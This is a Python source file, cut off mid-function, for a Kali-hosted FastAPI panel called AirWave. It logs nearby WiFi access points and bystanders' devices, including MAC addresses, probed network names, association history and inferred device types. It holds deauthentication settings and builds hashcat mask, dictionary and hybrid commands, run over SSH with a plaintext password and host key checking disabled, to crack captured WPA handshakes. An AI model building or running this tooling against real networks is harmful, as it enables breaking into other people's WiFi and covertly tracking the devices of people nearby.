#!/usr/bin/env python3
"""
AirWave - Kali 主控端
FastAPI + 内嵌 Web UI，绑定 0.0.0.0:8000
访问方式：
  - Kali 本地: http://127.0.0.1:8000
  - 局域网:   http://<kali-ip>:8000
  - 公网:     路由器端口映射 8000 -> Kali
"""

import csv
import subprocess
import threading
import itertools
import time
import json
import os
import re
import select
from pathlib import Path
from fastapi import FastAPI, UploadFile, File
from fastapi.responses import HTMLResponse, FileResponse
from pydantic import BaseModel
from typing import Optional, List, Dict, Any

# ============================================================
# 配置与存储
# ============================================================
BASE_DIR = Path(__file__).parent
CONFIG_FILE = BASE_DIR / "config.json"
KNOWN_FILE = BASE_DIR / "known_wifi.json"
ASSETS_DIR = BASE_DIR / "assets"
ASSETS_DIR.mkdir(exist_ok=True)
SCANS_DIR = BASE_DIR / "scans"
SCANS_DIR.mkdir(exist_ok=True)
LIBRARY_DIR = BASE_DIR / "library"
LIBRARY_DIR.mkdir(exist_ok=True)
LIBRARY_FILE = LIBRARY_DIR / "wifi_library.json"
library_lock = threading.Lock()

DEFAULT_CONFIG = {
    "windows_host": "",
    "windows_user": "",
    "windows_password": "",
    "windows_port": 22,
    "hashcat_path": "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe",
    "hashcat_mask": "?d?d?d?d?d?d?d?d",
    "hashcat_mode": "22000",
    "hashcat_workload": 2,
    "hashcat_device": 2,
    "hashcat_force": True,
    "wordlist_dir": "",
    "scan_duration": 45,
    "scan_refresh": 2,
    "scan_continuous": False,
    "deauth_rounds": 3,
    "deauth_frames": 10,
    "deauth_wait": 18,
}


def load_config() -> dict:
    if CONFIG_FILE.exists():
        try:
            return {**DEFAULT_CONFIG, **json.loads(CONFIG_FILE.read_text(encoding="utf-8"))}
        except Exception:
            pass
    return DEFAULT_CONFIG.copy()


def save_config(cfg: dict):
    CONFIG_FILE.write_text(json.dumps(cfg, indent=2, ensure_ascii=False), encoding="utf-8")


def load_known() -> list:
    if KNOWN_FILE.exists():
        try:
            return json.loads(KNOWN_FILE.read_text(encoding="utf-8"))
        except Exception:
            pass
    return []


def save_known(lst: list):
    KNOWN_FILE.write_text(json.dumps(lst, indent=2, ensure_ascii=False), encoding="utf-8")


# ---- WiFi 资源库（永久记录每个 AP 的扫描历史与见过的客户端） ----

def load_library() -> dict:
    try:
        if LIBRARY_FILE.exists():
            data = json.loads(LIBRARY_FILE.read_text(encoding="utf-8"))
            if isinstance(data, dict) and isinstance(data.get("aps"), dict):
                devices = data.get("devices")
                return {
                    "version": data.get("version", 1),
                    "updated_at": data.get("updated_at", ""),
                    "aps": data["aps"],
                    "devices": devices if isinstance(devices, dict) else {},
                }
    except Exception:
        pass
    return {"version": 2, "updated_at": "", "aps": {}, "devices": {}}


def save_library(lib: dict):
    tmp = LIBRARY_FILE.with_suffix(".tmp")
    tmp.write_text(json.dumps(lib, ensure_ascii=False, indent=1), encoding="utf-8")
    os.replace(tmp, LIBRARY_FILE)


def _probe_list(raw) -> list:
    """把 airodump 的 Probed ESSIDs 规范成去重列表。"""
    if isinstance(raw, str):
        chunks = [raw]
    elif isinstance(raw, (list, tuple)):
        chunks = list(raw)
    else:
        return []
    out = []
    for chunk in chunks:
        if chunk is None:
            continue
        for item in str(chunk).split(","):
            s = item.strip()
            if not s:
                continue
            low = s.lower()
            if low in ("(not associated)", "not associated", "(hidden ssid)", "hidden ssid", "<any>", "(any)"):
                continue
            if s not in out:
                out.append(s)
    return out[:50]


def _merge_probe_history(rec: dict, ssids: list, started_str: str, now_str: str):
    """把本次探测到的 SSID 合并进设备/客户端记录，保留首末时间与次数。"""
    ssids = _probe_list(ssids)
    if not ssids:
        return
    hist = rec.get("probe_history")
    if not isinstance(hist, list):
        hist = []
    idx = {str(h.get("ssid", "")): h for h in hist if isinstance(h, dict) and h.get("ssid")}
    for ssid in ssids:
        e = idx.get(ssid)
        if e is None:
            e = {"ssid": ssid, "count": 0, "first_seen": started_str, "last_seen": now_str}
            hist.append(e)
            idx[ssid] = e
        e["count"] = int(e.get("count", 0) or 0) + 1
        e["first_seen"] = min([x for x in (e.get("first_seen", ""), started_str) if x] or ["", started_str])
        e["last_seen"] = max([x for x in (e.get("last_seen", ""), now_str) if x] or ["", now_str])
    rec["probe_history"] = hist[-100:]
    known = _probe_list(rec.get("probed_essids"))
    for ssid in ssids:
        if ssid not in known:
            known.append(ssid)
    rec["probed_essids"] = known[:50]


def _device_default(mac: str, now_str: str) -> dict:
    return {
        "mac": mac,
        "vendor": "",
        "first_seen": now_str,
        "last_seen": now_str,
        "seen": 0,
        "best_rssi": None,
        "last_rssi": None,
        "packets": 0,
        "is_random": False,
        "device_type": "unknown",
        "device_type_label": "未知",
        "device_type_confidence": 0.0,
        "device_type_evidence": [],
        "device_type_source": "local_rule",
        "device_type_updated_at": "",
        "sta_first_seen": "",
        "sta_last_seen": "",
        "association": "none",
        "current_bssid": "",
        "current_essid": "",
        "last_bssid": "",
        "last_essid": "",
        "first_associated_at": "",
        "last_associated_at": "",
        "last_unassociated_at": "",
        "probed_essids": [],
        "probe_history": [],
        "probe_events": [],
        "association_history": [],
        "last_state": "none",
        "updated_at": now_str,
    }


def _classify_device(d: dict) -> dict:
    """本地被动分类：厂商、Probe SSID、随机 MAC、流量行为，不依赖连入设备。

    只输出“推断”，不声称具体型号；没有证据时返回 unknown。
    """
    vendor = str(d.get("vendor") or "").lower()
    raw_probes = d.get("probed_essids") or []
    if isinstance(raw_probes, str):
        raw_probes = [raw_probes]
    probes = [str(x).lower() for x in raw_probes]
    probe_text = " ".join(probes)
    is_random = bool(d.get("is_random"))
    try:
        packets = int(d.get("packets") or 0)
    except Exception:
        packets = 0
    evidence = []

    def result(kind, label, confidence, reason):
        if reason:
            evidence.append(reason)
        return {
            "device_type": kind,
            "device_type_label": label,
            "device_type_confidence": round(float(confidence), 2),
            "device_type_evidence": evidence[:4],
            "device_type_source": "local_rule",
        }

    # 1) Probe SSID 里的强特征：智能家居、摄像头、打印机、电视
    iot_tokens = ("yeelink", "yeelight", "miiot", "miio", "miot", "ciot", "tuya", "smartlife",
                  "ewelink", "sonoff", "tasmota", "espressif", "esp32", "esp8266",
                  "shelly", "meross", "wemo", "hue", "lifx", "aqara", "broadlink",
                  "orvibo", "govee", "nanoleaf", "switchbot", "roborock", "ecovacs")
    if any(t in probe_text for t in iot_tokens) or any(t in vendor for t in ("bouffalo", "espressif", "tuya", "yeelight")):
        if any(t in probe_text for t in ("light", "ceiling", "bulb", "lamp")):
            return result("iot_light", "智能灯", 0.88, "Probe/厂商含灯具特征")
        if any(t in probe_text for t in ("plug", "socket", "switch")):
            return result("iot_plug", "智能插座/开关", 0.85, "Probe 含插座/开关特征")
        if any(t in probe_text for t in ("vacuum", "robot", "roborock", "ecovacs")):
            return result("iot_vacuum", "扫地机器人", 0.85, "Probe 含扫地机器人特征")
        if any(t in probe_text for t in ("camera", "ipc", "cctv", "nvr", "dahua", "hikvision", "ezviz", "reolink")):
            return result("camera", "摄像头", 0.88, "Probe/厂商含摄像头特征")
        return result("iot", "IoT 设备", 0.75, "Probe/厂商含 IoT 特征")

    if any(t in probe_text for t in ("printer", "epson", "canon", "brother", "xerox")) or \
            any(t in vendor for t in ("brother", "epson", "xerox")):
        return result("printer", "打印机", 0.75, "Probe/厂商含打印机特征")

    if any(t in probe_text for t in ("camera", "ipc", "cctv", "nvr", "dahua", "hikvision", "ezviz", "reolink")) or \
            any(t in vendor for t in ("hikvision", "dahua", "ezviz", "reolink")):
        return result("camera", "摄像头", 0.85, "Probe/厂商含摄像头特征")

    if any(t in probe_text for t in ("tv", "roku", "appletv", "chromecast", "firetv", "smartcast")):
        return result("tv", "电视/投屏设备", 0.75, "Probe 含电视/投屏特征")

    # 2) 厂商只能给到“设备族”，不能精确到型号
    if "apple" in vendor:
        return result("apple", "Apple 设备（类型待定）", 0.60, "厂商为 Apple")
    if any(t in vendor for t in ("samsung", "xiaomi", "huawei", "oppo", "vivo", "oneplus", "realme", "motorola")):
        return result("phone", "手机/平板（推断）", 0.55, "厂商为移动终端厂商")
    if any(t in vendor for t in ("intel", "dell", "lenovo", "asus", "acer", "msi", "razer", "micro-star")):
        return result("computer", "电脑（推断）", 0.55, "厂商为 PC/笔电厂商")

    # 3) 行为兜底，置信度刻意压低，避免把猜测当事实
    if is_random:
        return result("phone", "手机（随机 MAC 推断）", 0.50, "使用随机 MAC，常见于手机")
    if packets >= 500 and len(probes) >= 2:
        return result("computer", "电脑/手机（高流量推断）", 0.42, "包量较高且探测多个 SSID")

    return result("unknown", "未知", 0.0, "")


def _apply_device_type(d: dict, now_str: str = ""):
    """写入设备类型推断；人工标记优先，不被规则覆盖。"""
    if not isinstance(d, dict):
        return
    if str(d.get("device_type_source") or "") == "manual":
        return
    d.update(_classify_device(d))
    d["device_type_updated_at"] = now_str or d.get("updated_at") or ""


def _upsert_device(devices: dict, station: dict, ap_essid: str, started_str: str, now_str: str):
    """把一条 Station 记录写入设备档案（已关联与未关联共用同一份历史）。"""
    mac = str(station.get("mac") or "").strip().lower()
    if not mac:
        return
    d = devices.get(mac)
    if not isinstance(d, dict):
        d = _device_default(mac, now_str)
        devices[mac] = d
    for f, default in _device_default(mac, now_str).items():
        d.setdefault(f, default)

    bssid = str(station.get("bssid") or "").strip()
    assoc = station.get("association")
    if assoc not in ("associated", "none"):
        assoc = "associated" if bssid and bssid.lower() not in ("(not associated)", "not associated") else "none"
    if assoc == "associated" and not bssid:
        assoc = "none"

    d["vendor"] = station.get("vendor") or d.get("vendor", "")
    d["is_random"] = bool(station.get("is_random", d.get("is_random", False)))
    first = str(station.get("sta_first_seen") or "").strip()
    last = str(station.get("sta_last_seen") or "").strip()
    if first:
        d["sta_first_seen"] = first if not d.get("sta_first_seen") else min(d["sta_first_seen"], first)
        d["first_seen"] = min([x for x in (d.get("first_seen", ""), first, started_str) if x])
    else:
        d["first_seen"] = min([x for x in (d.get("first_seen", ""), started_str) if x] or [started_str])
    if last:
        d["sta_last_seen"] = last if not d.get("sta_last_seen") else max(d["sta_last_seen"], last)
    d["last_seen"] = max([x for x in (d.get("last_seen", ""), last, now_str) if x] or [now_str])
    d["seen"] = int(d.get("seen", 0) or 0) + 1
    try:
        rssi = int(station.get("power", station.get("last_rssi", -99)))
    except Exception:
        rssi = -99
    if rssi > -99:
        d["last_rssi"] = rssi
        d["best_rssi"] = max(int(d.get("best_rssi") or -999), rssi)
    try:
        d["packets"] = max(int(d.get("packets", 0) or 0), int(station.get("packets", 0) or 0))
    except Exception:
        pass

    if assoc == "associated":
        d["association"] = "associated"
        d["current_bssid"] = bssid
        d["current_essid"] = ap_essid or d.get("current_essid", "")
        d["last_bssid"] = bssid
        d["last_essid"] = ap_essid or d.get("last_essid", "")
        d["last_associated_at"] = now_str
        if not d.get("first_associated_at"):
            d["first_associated_at"] = started_str
    else:
        d["association"] = "none"
        d["current_bssid"] = ""
        d["current_essid"] = ""
        d["last_unassociated_at"] = now_str

    state = d["association"]
    if d.get("last_state") != state:
        hist = d.get("association_history")
        if not isinstance(hist, list):
            hist = []
        hist.append({"at": started_str, "state": state, "bssid": bssid, "essid": ap_essid or ""})
        d["association_history"] = hist[-50:]
        d["last_state"] = state

    ssids = _probe_list(station.get("probed_essids"))
    if ssids:
        _merge_probe_history(d, ssids, started_str, now_str)
        events = d.get("probe_events")
        if not isinstance(events, list):
            events = []
        events.append({"at": started_str, "state": state, "bssid": bssid, "ssids": ssids})
        d["probe_events"] = events[-200:]
    _apply_device_type(d, now_str)
    d["updated_at"] = now_str


def _merge_device_record(cur: dict, rec: dict):
    """导入外部库时合并设备档案。"""
    cur.setdefault("mac", rec.get("mac", ""))
    cur["first_seen"] = min([x for x in (cur.get("first_seen", ""), rec.get("first_seen", "")) if x] or [""])
    cur["last_seen"] = max([x for x in (cur.get("last_seen", ""), rec.get("last_seen", "")) if x] or [""])
    cur["seen"] = max(int(cur.get("seen", 0) or 0), int(rec.get("seen", 0) or 0))
    cur["packets"] = max(int(cur.get("packets", 0) or 0), int(rec.get("packets", 0) or 0))
    cur["best_rssi"] = max(int(cur.get("best_rssi") or -999), int(rec.get("best_rssi") or -999))
    if str(rec.get("last_seen", "")) >= str(cur.get("updated_at", "")):
        cur["last_rssi"] = rec.get("last_rssi", cur.get("last_rssi"))
    cur["vendor"] = cur.get("vendor") or rec.get("vendor", "")
    cur["is_random"] = bool(cur.get("is_random") or rec.get("is_random"))
    cur["association"] = rec.get("association", cur.get("association", "none"))
    for f in ("current_bssid", "current_essid", "last_bssid", "last_essid",
              "first_associated_at", "last_associated_at", "last_unassociated_at", "last_state"):
        if rec.get(f):
            cur[f] = rec[f]
    known = _probe_list(cur.get("probed_essids"))
    for s in _probe_list(rec.get("probed_essids")):
        if s not in known:
            known.append(s)
    cur["probed_essids"] = known[:50]
    hist = cur.get("probe_history") if isinstance(cur.get("probe_history"), list) else []
    idx = {str(h.get("ssid", "")): h for h in hist if isinstance(h, dict) and h.get("ssid")}
    for h in (rec.get("probe_history") or []):
        if not isinstance(h, dict) or not h.get("ssid"):
            continue
        e = idx.get(str(h["ssid"]))
        if e is None:
            hist.append(dict(h))
            idx[str(h["ssid"])] = hist[-1]
        else:
            e["count"] = max(int(e.get("count", 0) or 0), int(h.get("count", 0) or 0))
            e["first_seen"] = min([x for x in (e.get("first_seen", ""), h.get("first_seen", "")) if x] or [""])
            e["last_seen"] = max([x for x in (e.get("last_seen", ""), h.get("last_seen", "")) if x] or [""])
    cur["probe_history"] = hist[-100:]
    for f in ("probe_events", "association_history"):
        a = cur.get(f) if isinstance(cur.get(f), list) else []
        seen = json.dumps(a, ensure_ascii=False, sort_keys=True)
        for e in (rec.get(f) or []):
            if json.dumps([e], ensure_ascii=False, sort_keys=True) not in seen:
                a.append(e)
        cur[f] = a[-200:]
    cur["updated_at"] = max(str(cur.get("updated_at", "")), str(rec.get("updated_at", "")))


def record_scan_to_library(aps: list, started_at: float, duration: int, stations=None):
    if not aps and not stations:
        return
    started_str = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(started_at))
    now_str = time.strftime("%Y-%m-%d %H:%M:%S")
    with library_lock:
        lib = load_library()
        if not isinstance(lib.get("devices"), dict):
            lib["devices"] = {}

        # 先建立 AP 的 SSID 索引，供设备档案记录“当前关联 AP”
        ap_essids = {}
        for ap in aps:
            bssid = (ap.get("bssid") or "").strip()
            if bssid:
                ap_essids[bssid.lower()] = ap.get("essid", "")

        for ap in aps:
            bssid = (ap.get("bssid") or "").strip()
            if not bssid:
                continue
            key = bssid.lower()
            rec = lib["aps"].get(key)
            if not rec:
                rec = {"bssid": bssid, "essid": ap.get("essid", ""), "channel": str(ap.get("channel", "")),
                       "first_seen": started_str, "last_seen": now_str, "scan_count": 0,
                       "total_scan_seconds": 0, "scans": [], "clients": {}}
                lib["aps"][key] = rec
            # 兼容旧库：补齐采集字段
            for f, default in (("frequency", 0), ("auth_mode", ""), ("privacy", ""), ("cipher", ""),
                               ("authentication", ""), ("vendor", ""), ("type", "WIFI"),
                               ("best_rssi", None), ("last_rssi", None), ("beacons", 0), ("ivs", 0),
                               ("lan_ip", ""), ("key", ""), ("speed", "")):
                rec.setdefault(f, default)
            rec["essid"] = ap.get("essid") or rec.get("essid", "")
            rec["channel"] = str(ap.get("channel") or rec.get("channel", ""))
            rec["frequency"] = ap.get("frequency") or rec.get("frequency", 0) or channel_to_frequency(rec["channel"])
            rec["privacy"] = ap.get("privacy") or rec.get("privacy", "")
            rec["cipher"] = ap.get("cipher") or rec.get("cipher", "")
            rec["authentication"] = ap.get("authentication") or rec.get("authentication", "")
            rec["auth_mode"] = ap.get("auth_mode") or rec.get("auth_mode", "") or build_auth_mode(rec["privacy"], rec["cipher"], rec["authentication"])
            rec["vendor"] = ap.get("vendor") or rec.get("vendor", "") or lookup_mac_vendor(bssid)
            rec["speed"] = ap.get("speed") or rec.get("speed", "")
            rec["lan_ip"] = ap.get("lan_ip") or rec.get("lan_ip", "")
            rec["key"] = ap.get("key") or rec.get("key", "")
            rec["beacons"] = max(int(rec.get("beacons", 0) or 0), int(ap.get("beacons", 0) or 0))
            rec["ivs"] = max(int(rec.get("ivs", 0) or 0), int(ap.get("ivs", 0) or 0))
            rssi = ap.get("rssi", ap.get("power", -99))
            try:
                rssi = int(rssi)
            except Exception:
                rssi = -99
            rec["last_rssi"] = rssi
            rec["best_rssi"] = max(int(rec.get("best_rssi") or -999), rssi)
            rec["first_seen"] = rec.get("first_seen") or started_str
            rec["last_seen"] = now_str
            rec["scan_count"] = int(rec.get("scan_count", 0)) + 1
            rec["total_scan_seconds"] = int(rec.get("total_scan_seconds", 0)) + max(1, int(duration))
            cl_macs = []
            for c in (ap.get("clients") or []):
                mac = (c.get("mac") or "").strip().lower()
                if not mac:
                    continue
                cl_macs.append(mac)
                crec = rec["clients"].get(mac)
                if crec is None:
                    crec = {"mac": mac, "vendor": c.get("vendor", ""),
                            "first_seen": now_str, "last_seen": now_str, "seen": 0,
                            "best_rssi": None, "last_rssi": None,
                            "packets": 0, "is_random": False,
                            "sta_first_seen": "", "sta_last_seen": "",
                            "probed_essids": [], "probe_history": []}
                for f, default in (("probe_history", []), ("association", "associated"),
                                   ("current_bssid", bssid), ("current_essid", rec.get("essid", ""))):
                    crec.setdefault(f, default)
                crec["vendor"] = c.get("vendor") or crec.get("vendor", "")
                sta_first = str(c.get("sta_first_seen") or "").strip()
                sta_last = str(c.get("sta_last_seen") or "").strip()
                if sta_first:
                    crec["sta_first_seen"] = sta_first
                    crec["first_seen"] = min(str(crec.get("first_seen") or sta_first), sta_first)
                if sta_last:
                    crec["sta_last_seen"] = sta_last
                    crec["last_seen"] = max(str(crec.get("last_seen") or sta_last), sta_last, now_str)
                else:
                    crec["last_seen"] = now_str
                probed = _probe_list(c.get("probed_essids"))
                if probed:
                    _merge_probe_history(crec, probed, sta_first or started_str, sta_last or now_str)
                crec["seen"] = int(crec.get("seen", 0)) + 1
                try:
                    crssi = int(c.get("power", -99))
                except Exception:
                    crssi = -99
                if crssi > -99:
                    crec["last_rssi"] = crssi
                    crec["best_rssi"] = max(int(crec.get("best_rssi") or -999), crssi)
                    crec["packets"] = max(int(crec.get("packets", 0) or 0), int(c.get("packets", 0) or 0))
                crec["is_random"] = bool(c.get("is_random", crec.get("is_random", False)))
                rec["clients"][mac] = crec
            rec["scans"].append({"at": started_str, "duration": max(1, int(duration)),
                                 "rssi": rssi, "channel": rec["channel"], "frequency": rec["frequency"],
                                 "auth_mode": rec["auth_mode"],
                                 "lat": None, "lon": None, "alt": None, "accuracy": None,
                                 "client_count": len(cl_macs), "clients": cl_macs[:50]})
            rec["scans"] = rec["scans"][-200:]

        # 统一设备档案：已关联客户端 + 未关联/探测中的 Station 都写进 devices
        station_list = []
        if stations:
            station_list = [dict(s) for s in stations if isinstance(s, dict) and s.get("mac")]
        if not station_list:
            for ap in aps:
                bssid = (ap.get("bssid") or "").strip()
                for c in (ap.get("clients") or []):
                    s = dict(c)
                    s["bssid"] = bssid
                    s["association"] = "associated"
                    station_list.append(s)
        # AP 客户端里的 Probe/首末时间补充到同 MAC 的 Station 记录
        by_mac = {str(s.get("mac", "")).lower(): s for s in station_list}
        for ap in aps:
            bssid = (ap.get("bssid") or "").strip()
            for c in (ap.get("clients") or []):
                mac = str(c.get("mac", "")).lower()
                s = by_mac.get(mac)
                if s is None:
                    s = dict(c)
                    s["mac"] = mac
                    s["bssid"] = bssid
                    s["association"] = "associated"
                    station_list.append(s)
                    by_mac[mac] = s
                else:
                    s["bssid"] = bssid
                    s["association"] = "associated"
                    if not s.get("probed_essids"):
                        s["probed_essids"] = c.get("probed_essids") or []
                    for f in ("sta_first_seen", "sta_last_seen"):
                        if not s.get(f) and c.get(f):
                            s[f] = c[f]
        seen_macs = set()
        for s in station_list:
            mac = str(s.get("mac", "")).strip().lower()
            if not mac or mac in seen_macs:
                continue
            seen_macs.add(mac)
            bssid = str(s.get("bssid") or "").strip()
            st_first = str(s.get("sta_first_seen") or "").strip() or started_str
            st_last = str(s.get("sta_last_seen") or "").strip() or now_str
            _upsert_device(lib["devices"], s, ap_essids.get(bssid.lower(), ""), st_first, st_last)

        lib["updated_at"] = now_str
        lib["version"] = max(int(lib.get("version", 1) or 1), 2)
        save_library(lib)


def merge_library(other: dict):
    with library_lock:
        lib = load_library()
        for key, rec in (other.get("aps") or {}).items():
            if not isinstance(rec, dict):
                continue
            k = (rec.get("bssid") or key).lower()
            cur = lib["aps"].get(k)
            if not cur:
                lib["aps"][k] = rec
                continue
            cur["essid"] = cur.get("essid") or rec.get("essid", "")
            cur["channel"] = cur.get("channel") or rec.get("channel", "")
            for f in ("frequency", "auth_mode", "privacy", "cipher", "authentication", "vendor",
                      "speed", "lan_ip", "key", "type"):
                if not cur.get(f) and rec.get(f):
                    cur[f] = rec[f]
            cur["beacons"] = max(int(cur.get("beacons", 0) or 0), int(rec.get("beacons", 0) or 0))
            cur["ivs"] = max(int(cur.get("ivs", 0) or 0), int(rec.get("ivs", 0) or 0))
            cur_f = cur.get("first_seen", "") or rec.get("first_seen", "")
            rec_f = rec.get("first_seen", "") or cur.get("first_seen", "")
            cur["first_seen"] = min([x for x in (cur_f, rec_f) if x] or [""])
            cur["last_seen"] = max(cur.get("last_seen", "") or "", rec.get("last_seen", "") or "")
            cur.setdefault("scans", [])
            cur.setdefault("clients", {})
            seen = {(s.get("at"), s.get("duration")) for s in cur.get("scans", [])}
            added = 0
            added_secs = 0
            for s in rec.get("scans", []):
                if (s.get("at"), s.get("duration")) not in seen:
                    cur["scans"].append(s)
                    seen.add((s.get("at"), s.get("duration")))
                    added += 1
                    added_secs += int(s.get("duration", 0) or 0)
            cur["scan_count"] = int(cur.get("scan_count", 0)) + added
            cur["total_scan_seconds"] = int(cur.get("total_scan_seconds", 0)) + added_secs
            cur["scans"] = cur["scans"][-200:]
            rssis = [int(s.get("rssi")) for s in cur["scans"] if isinstance(s.get("rssi"), int)]
            if rssis:
                cur["best_rssi"] = max(rssis)
                newest = max(cur["scans"], key=lambda s: s.get("at", ""))
                cur["last_rssi"] = newest.get("rssi")
            else:
                cur["best_rssi"] = max(int(cur.get("best_rssi") or -999), int(rec.get("best_rssi") or -999))
                cur["last_rssi"] = cur.get("last_rssi") or rec.get("last_rssi")
            for mac, crec in (rec.get("clients") or {}).items():
                c = cur["clients"].get(mac)
                if not c:
                    cur["clients"][mac] = crec
                else:
                    c["seen"] = max(int(c.get("seen", 0)), int(crec.get("seen", 0)))
                    c["last_seen"] = max(c.get("last_seen", "") or "", crec.get("last_seen", "") or "")
                    cf = [x for x in (c.get("first_seen", ""), crec.get("first_seen", "")) if x]
                    c["first_seen"] = min(cf) if cf else ""
        if not isinstance(lib.get("devices"), dict):
            lib["devices"] = {}
        for mac, drec in (other.get("devices") or {}).items():
            if not isinstance(drec, dict):
                continue
            k = str(drec.get("mac") or mac).strip().lower()
            if not k:
                continue
            cur = lib["devices"].get(k)
            if not cur:
                lib["devices"][k] = drec
            else:
                _merge_device_record(cur, drec)
        lib["version"] = max(int(lib.get("version", 1) or 1), 2)
        lib["updated_at"] = time.strftime("%Y-%m-%d %H:%M:%S")
        save_library(lib)


def ssh_cmd(cfg: dict) -> list:
    """构造 SSH 命令前缀，有密码用 sshpass，无密码用免密"""
    base = ["ssh", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no"]
    pwd = cfg.get("windows_password", "").strip()
    if pwd:
        base = ["sshpass", "-p", pwd] + base
    port = str(cfg.get("windows_port", 22))
    return base + ["-p", port, f"{cfg['windows_user']}@{cfg['windows_host']}"]


def scp_cmd(cfg: dict) -> list:
    """构造 SCP 命令前缀"""
    base = ["scp", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no"]
    pwd = cfg.get("windows_password", "").strip()
    if pwd:
        base = ["sshpass", "-p", pwd] + base
    port = str(cfg.get("windows_port", 22))
    return base + ["-P", port]


# ============================================================
# Windows 节点：字典目录 / 字典预切分 / Hashcat 参数与实时进度
# ============================================================
def _win_norm(p: str) -> str:
    return (p or "").replace("\\", "/")


def _hashcat_parts(cfg: dict):
    hp = _win_norm(cfg.get("hashcat_path", ""))
    if "/" not in hp:
        return "", "hashcat.exe"
    return hp.rsplit("/", 1)[0], hp.rsplit("/", 1)[-1]


def _wordlist_dir(cfg: dict) -> str:
    wd = (cfg.get("wordlist_dir") or "").strip()
    if wd:
        return _win_norm(wd).rstrip("/")
    return _hashcat_parts(cfg)[0].rstrip("/") + "/wordlists"


def _ps_quote(s: str) -> str:
    return "'" + str(s).replace("'", "''") + "'"


def list_wordlists(cfg: dict) -> List[Dict[str, Any]]:
    d = _wordlist_dir(cfg)
    ps = (f"Get-ChildItem -LiteralPath {_ps_quote(d)} -Filter *.txt -ErrorAction SilentlyContinue "
          f"| Sort-Object Name | Select-Object Name,Length | ConvertTo-Json -Compress")
    r = subprocess.run(ssh_cmd(cfg) + [f'powershell -Command "{ps}"'],
                       capture_output=True, text=True, timeout=40)
    data = None
    for line in (r.stdout or "").splitlines():
        line = line.strip()
        if line.startswith("{") or line.startswith("["):
            data = line
    if not data:
        return []
    try:
        j = json.loads(data)
    except Exception:
        return []
    if isinstance(j, dict):
        j = [j]
    out = []
    for it in j:
        try:
            out.append({"name": it.get("Name", ""), "size": int(it.get("Length", 0))})
        except Exception:
            continue
    return [x for x in out if x["name"]]


_CHARSET_REGEX = {
    "digit": r"^[0-9]+$",
    "lower": r"^[a-z]+$",
    "upper": r"^[A-Z]+$",
    "lower_digit": r"^[a-z0-9]+$",
    "upper_lower_digit": r"^[A-Za-z0-9]+$",
    "lower_upper_digit_symbol": r"^[A-Za-z0-9!@#$%^&*()_+\-=\[\]{};:,.<>/?|~`]+$",
    "any": r".*",
}


def filter_wordlist(cfg: dict, name: str, length: int, charset: str) -> Dict[str, Any]:
    """按长度+字符集预切分字典，输出 filtered_<len>_<charset>.txt"""
    d = _wordlist_dir(cfg)
    src = f"{d}/{os.path.basename(name)}"
    out = f"{d}/filtered_{int(length)}_{charset}.txt"
    rx = _CHARSET_REGEX.get(charset, r".*")
    cond = f"$_.Length -eq {int(length)} -and $_ -match {_ps_quote(rx)}"
    if charset == "lower_digit":
        cond += " -and $_ -match '[a-z]' -and $_ -match '[0-9]'"
    ps = (f"Get-Content -LiteralPath {_ps_quote(src)} -ErrorAction Stop "
          f"| Where-Object {{ {cond} }} "
          f"| Set-Content -LiteralPath {_ps_quote(out)} -Encoding utf8; "
          f"@(Get-Content -LiteralPath {_ps_quote(out)} | Measure-Object -Line).Lines")
    r = subprocess.run(ssh_cmd(cfg) + [f'powershell -Command "{ps}"'],
                       capture_output=True, text=True, timeout=180)
    count = None
    for line in reversed((r.stdout or "").strip().splitlines()):
        if line.strip().isdigit():
            count = int(line.strip())
            break
    if r.returncode != 0 and count is None:
        return {"ok": False, "error": ((r.stderr or r.stdout or "").strip()[-300:] or "过滤失败")}
    return {"ok": True, "path": out, "count": count}


def build_hashcat_ps(cfg: dict, hash_rel: str, p: dict) -> str:
    """按攻击模式拼 Hashcat 命令（mask / dict / hybrid6 / hybrid7）"""
    d, exe = _hashcat_parts(cfg)
    mode = (p.get("mode") or "mask").strip()
    hash_mode = str(p.get("hash_mode") or cfg.get("hashcat_mode", "22000"))
    mask = (p.get("mask") or cfg.get("hashcat_mask") or "?d?d?d?d?d?d?d?d").strip()
    charset = (p.get("charset") or "").strip()
    dict_name = (p.get("dictionary") or "").strip()
    dict_path = f"{_wordlist_dir(cfg)}/{dict_name}" if dict_name else ""
    workload = int(p.get("workload") or cfg.get("hashcat_workload", 2) or 2)
    device = int(p.get("device") or cfg.get("hashcat_device", 2) or 2)
    force = p.get("force")
    if force is None:
        force = bool(cfg.get("hashcat_force", True))

    chars = ""
    if charset:
        chars = f" -1 {_ps_quote(charset)}"

    if mode == "dict":
        if not dict_path:
            raise ValueError("未选择字典文件")
        body = f"-a 0 -m {hash_mode} {hash_rel} {_ps_quote(dict_path)}"
    elif mode == "hybrid6":
        if not dict_path:
            raise ValueError("混合模式需要选择字典文件")
        body = f"-a 6 -m {hash_mode} {hash_rel} {_ps_quote(dict_path)} {_ps_quote(mask)}"
    elif mode == "hybrid7":
        if not dict_path:
            raise ValueError("混合模式需要选择字典文件")
        body = f"-a 7 -m {hash_mode} {hash_rel} {_ps_quote(mask)} {_ps_quote(dict_path)}"
    else:
        body = f"-a 3 -m {hash_mode} {hash_rel} {_ps_quote(mask)}{chars}"

    opts = f" -w {workload} -D {device}" + (" --force" if force else "") + " --potfile-disable --status --status-timer 3"
    return f"cd {_ps_quote(d)}; .\\{exe} " + body + opts


def _parse_hashcat_line(line: str):
    st = attack_state
    m = re.search(r"Progress\.*:\s*(\d+)/(\d+)\s*\(([\d.]+)%\)", line)
    if m:
        st["progress"] = {"done": int(m.group(1)), "total": int(m.group(2)),
                          "percent": float(m.group(3))}
    if "Speed" in line and ":" in line:
        st["speed"] = line.split(":", 1)[1].strip()
    if "Recovered" in line and ":" in line:
        st["recovered"] = line.split(":", 1)[1].strip()
    if line.strip().startswith("Status") and ":" in line:
        st["hashcat_status"] = line.split(":", 1)[1].strip()


def run_hashcat_stream(cfg: dict, ps_inner: str, timeout: int = 1800) -> str:
    """SSH 前台跑 Hashcat，逐行读取状态，实时更新 progress/speed"""
    global attack_state
    proc = subprocess.Popen(
        ssh_cmd(cfg) + [f'powershell -Command "{ps_inner.replace(chr(34), chr(92) + chr(34))}"'],
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
    )
    lines: List[str] = []
    deadline = time.time() + timeout
    try:
        while True:
            if time.time() > deadline:
                proc.kill()
                lines.append("TIMEOUT")
                break
